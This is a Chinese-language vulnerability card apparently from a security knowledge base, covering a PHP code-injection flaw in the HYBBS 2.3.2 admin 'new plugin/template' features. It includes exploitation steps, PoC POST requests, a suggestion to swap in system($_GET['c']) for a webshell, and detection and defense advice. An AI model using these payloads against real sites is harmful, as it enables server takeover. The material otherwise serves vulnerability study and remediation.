---
id: web-php-rce-hybbs-plugin-template-name-code-injection-conf-php
title: HYBBS 后台插件/模板名称未过滤写入 conf.php：name 参数闭合单引号注入 PHP 代码执行
type: scenario
domain: web
path: web/php/rce
technique: hybbs-plugin-template-name-code-injection
tags:
- php
- hybbs
- cms
- code-injection
- file-write
- conf-php
- rce
cve: []
severity: high
confidence: high
affected_versions: HYBBS 2.3.2（原文审计版本）
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V886
  verified_at: '2026-11-17T03:33:22+08:00'
  notes: 已对照原文与 57 张截图逐张核对：图01/08 显示 Admin::code 中 file_put_contents(PLUGIN_PATH.$name2.'/conf.php', "<?php return array('name' => '{$name}',...")；图03 后台新建插件填 test',phpinfo(),'；图10 生成 Plugin/test/conf.php 内容 'name' => 'test',phpinfo(),''；图11 访问 /Plugin/test/conf.php 出现 PHP 5.6.27 phpinfo。模板分支同（图27 Admin::View file_put_contents VIEW_PATH.$name2.'/conf.php'、图29 模板名 ',phpinfo(),'、图35 生成 View/test22/conf.php、图36 访问 /view/test22/conf.php 出现 PHP 7.0.12 phpinfo），卡中原理/触发条件/PoC 与原文一致；PoC 未本机复跑。affected_versions 标注为 HYBBS 2.3.2（原文审计版本），未扩展为受影响区间。dedup：与 TuziCMS 配置写入、install 配置注入等为同模式不同产品（related 非同链），dedup_review 成立。无 sources/source_url。
url: /docs/web/php/rce/web-php-rce-hybbs-plugin-template-name-code-injection-conf-php/
draft: false
kb_aliases:
- HYBBS 插件名代码注入
- HYBBS 模板名代码注入
- HYBBS conf.php RCE
- admin/code.html 代码执行
- admin/view.html create_view 代码执行
---

## 一句话结论

HYBBS 2.3.2 后台「新建插件」（`?admin/code.html`，gn=add）与「新建模板」（`?admin/view.html`，gn=create_view）会把用户提交的名称直接拼进一段 PHP 数组源码并 `file_put_contents` 写成 `Plugin/<英文名>/conf.php` 或 `View/<英文名>/conf.php`；名称参数没有转义，提交 `test',phpinfo(),'` 即可闭合单引号在配置文件中插入任意 PHP 语句，访问对应 conf.php 即执行。

## 原理

- 后台路由经 HYBBS 的 Line 调度器实例化 `\Action\Admin` 并调用 `code`/`view` 方法，参数用 `X("post.xxx")` 取原始 POST 值。
- 新建插件分支（gn=add）：
  - `$name = X("post.name")`、`$name2 = X("post.name2")`（英文名）；
  - 若 `PLUGIN_PATH.$name2` 目录不存在则 `create_dir`；
  - `file_put_contents(PLUGIN_PATH.$name2.'/conf.php', "<?php return array('name' => '{$name}', 'user' => '{$user}', 'icon' => '{$icon}', 'mess' => '{$mess}', 'version' => '1.0');");`
- 新建模板分支（gn=create_view）逻辑相同：只判断 name/name2/mess 非空，随后把 `$name` 拼进 `VIEW_PATH.$name2."/conf.php"` 的 PHP 源码。
- 由于 `$name` 位于单引号字符串内且无 `addslashes`/`var_export`，输入 `test',phpinfo(),'` 生成：
  ```php
  'name' => 'test',phpinfo(),'',
  ```
  闭合字符串、插入 `phpinfo()` 语句、再开一个字符串，文件仍是合法 PHP；该 conf.php 位于 Web 可访问目录，直接请求即执行。
- 名称字段与英文名字段分离：代码注入用中文字段 `name`，目录名由 `name2` 控制且仍是合法路径，因此注入内容不会破坏文件路径。

## 触发条件

- 已登录 HYBBS 后台（管理员）。
- 目标为存在该写配置逻辑的 HYBBS 版本（原文审计 2.3.2）。
- `Plugin`/`View` 目录位于 Web 根下且 PHP 可执行（默认部署即可）。

## 利用步骤

1. 登录后台，进入「插件 → 新建插件」或「外观&模板 → 新建模板」。
2. 名称字段填入 `test',phpinfo(),'`（插件场景英文名任意，如 test；模板场景英文名如 test22），其余必填项随意填写后提交。
   - 插件请求示例：`?admin/code.html` POST `name=&gn=add&name=test%27%2Cphpinfo%28%29%2C%27&name2=test&user=test&mess=test`
3. 服务端生成 `Plugin/test/conf.php`（或 `View/test22/conf.php`），内容中 `name` 一行被注入 `phpinfo()`。
4. 访问 `http://target/Plugin/test/conf.php`（或 `/view/test22/conf.php`），phpinfo 页面出现即代码执行。
5. 将 `phpinfo()` 替换为 `system($_GET['c'])` 等载荷可进一步 getshell。

## PoC

```text
# 新建插件（backend）
POST /?admin/code.html HTTP/1.1
Content-Type: application/x-www-form-urlencoded

name=&gn=add&name=test%27%2Cphpinfo%28%29%2C%27&name2=test&user=test&mess=test

# 生成的 Plugin/test/conf.php 关键行
'name' => 'test',phpinfo(),'',

# 触发
GET /Plugin/test/conf.php
```

```text
# 新建模板（backend）
gn=create_view&name='%2Cphpinfo()%2C'&name2=test22&user=ch3ng&mess=test&code=
# 触发
GET /view/test22/conf.php
```

## 变体与关联

- [[web-php-rce-tuzicms-do-fenye-config-write-rce]]：另一款 CMS 的配置写入代码注入（I() 过滤不转义单引号），同类「可控值拼进 PHP 配置」模式。
- [[web-php-rce-install-config-unescaped-dbname]]：安装器数据库名注入写 config.php，同样是把 POST 值未转义拼进 PHP 配置文件。
- [[web-php-discuz-utility-convert-saveconfig-key-injection-webshell]]：配置导入数组键注入，与本卡的可控值闭合字符串互补。
- 变体：插件/模板的 user、mess、icon 等字段同样被拼进配置，可替换注入点；若 conf.php 不可直接访问，可通过其他文件包含点触发。

## 检测与防御

- 检测：后台新建插件/模板请求的名称字段含单引号、逗号、括号、`phpinfo`/`system` 等特征；Plugin/View 目录新增的 conf.php 内容中出现引号外的函数调用；Web 日志对 `/Plugin/*/conf.php`、`/view/*/conf.php` 的异常访问。
- 防御：写配置时使用 `var_export()`/`json_encode()` 或模板占位符生成 PHP 数组，禁止字符串拼接；对名称/英文名做白名单校验；禁止 Web 直接访问这些 conf.php（Web 规则或移出 Web 根）。
- 加固：后台访问控制与强口令；文件完整性监控 Plugin/View 目录。
